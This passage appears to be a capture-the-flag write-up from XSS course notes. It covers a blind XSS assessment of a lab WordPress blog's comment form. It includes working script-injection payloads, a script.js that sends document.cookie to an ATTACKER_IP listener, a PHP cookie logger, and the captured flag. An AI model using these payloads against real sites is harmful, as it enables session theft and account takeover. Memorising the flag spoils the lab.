> Even with all of the above in place, secure coding and configuration can still leave gaps — offensive testing (as practiced in Chapters 1–9) remains necessary to validate real-world resilience against XSS.

</details>

</details>

<details>
<summary><h2>🏆 Skill Assessment</h2></summary>

A Web Application Penetration Testing engagement for a company's new Security Blog, tasked specifically with testing for XSS vulnerabilities.

<details>
<summary><h3>Scenario</h3></summary>

<table width="100%">
<tr><td> 🎯 <b>Target</b> </td></tr>
<tr><td>

```
http://10.129.234.166/assessment/
```

</td></tr>
</table>

**Objective:** retrieve the value of the `flag` cookie.

</details>

<details>
<summary><h3>Reconnaissance</h3></summary>

Automated discovery (XSStrike) against the search parameter:

```
http://10.129.234.166/assessment/?s=hola
```

returned candidate payloads using `onmouseover` event handlers — but inspecting the reflection first showed it landed in **plain HTML text** inside a `<span>`:

```html
<h1 class="page-title">
    Results for "<span class="page-description search-term">hola</span>"
</h1>
```

Testing an HTML-breakout payload (`</span>"<script>alert(window.origin)</script>`) confirmed the back-end **HTML-encodes** all reflected output (`<` → `&lt;`, `"` → `&quot;`) in both the `<span>` and the search `<input value="">` — this entry point is **not exploitable**.

Pivoting to the blog's **comment form** (`wp-comments-post.php`) revealed a key clue in the post text:

> *"comments must be approved by an admin, so submitting them may take a few seconds."*

This indicates a **Blind XSS** scenario — the sink is the admin's moderation panel, not directly visible to the tester.

</details>

<details>
<summary><h3>Blind XSS Field Identification</h3></summary>

Candidate fields on the comment form: `comment` (textarea), `author`, `email`, `url` (input `value=""` attributes).

**Listener setup** on the attacker machine:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
mkdir /tmp/tmpserver/htb && cd /tmp/tmpserver/htb
sudo php -S 0.0.0.0:8080
```

</td></tr>
</table>

**One payload per field**, each pointing at a distinct path so the PHP server log reveals exactly which field executed:

```
# comment (textarea -> reflected as plain text/HTML content)
<script src=http://ATTACKER_IP:8080/comment></script>

# author (input value="")
"><script src=http://ATTACKER_IP:8080/author></script>

# email (input value="") — field enforces email format, use a valid address
email@email.com

# url (input value="")
"><script src=http://ATTACKER_IP:8080/url></script>
```

> **NOTE:** the `email` field validates format client-side, rejecting the payload — a valid-looking address was submitted there while keeping the payload in the remaining fields.

After submitting the comment once with all fields populated, the PHP server log confirmed execution once the admin opened the moderation panel:

```bash
[Mon Dec  7 21:06:00 2026] 10.129.234.166:50518 Accepted
[Mon Dec  7 21:06:00 2026] 10.129.234.166:50518 [404]: GET /url - No such file or directory
[Mon Dec  7 21:06:00 2026] 10.129.234.166:50518 Closing
```

The `GET /url` hit (even as a 404) confirmed the **`url` field** is the vulnerable injection point.

</details>

<details>
<summary><h3>Cookie Exfiltration</h3></summary>

With the vulnerable field and syntax confirmed, the attack chain is identical to [Stealing the Session Cookie](#) in Chapter 9: a remote `script.js` exfiltrates `document.cookie` to an `index.php` logger.

Save the exfil script on the attacker's machine, in the same directory the PHP server serves from:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
nano script.js
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🗄️ <b>JavaScript — script.js</b> </td></tr>
<tr><td>

```javascript
new Image().src='http://ATTACKER_IP:8080/index.php?c='+document.cookie
```

</td></tr>
</table>

Save the cookie-logging script in the same directory:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
nano index.php
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🗄️ <b>PHP — index.php</b> </td></tr>
<tr><td>

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

</td></tr>
</table>

Final comment payload in the `url` field:

```
"><script src=http://ATTACKER_IP:8080/script.js></script>
```

Server log after the admin viewed the moderation panel:

```bash
[Mon Dec  7 21:14:41 2026] 10.129.234.166:50662 [200]: GET /script.js
[Mon Dec  7 21:14:41 2026] 10.129.234.166:50664 [200]: GET /index.php?c=wordpress_test_cookie=WP%20Cookie%20check; wp-settings-time-2=1796696081; flag=HTB{cr055_5173_5cr1p71n6_n1nj4}
```

`cookies.txt`:

```bash
Victim IP: 10.129.234.166 | Cookie: wordpress_test_cookie=WP Cookie check
Victim IP: 10.129.234.166 | Cookie:  wp-settings-time-2=1796696081
Victim IP: 10.129.234.166 | Cookie:  flag=HTB{cr055_5173_5cr1p71n6_n1nj4}
```

**Flag:** `HTB{cr055_5173_5cr1p71n6_n1nj4}`

</details>

</details>
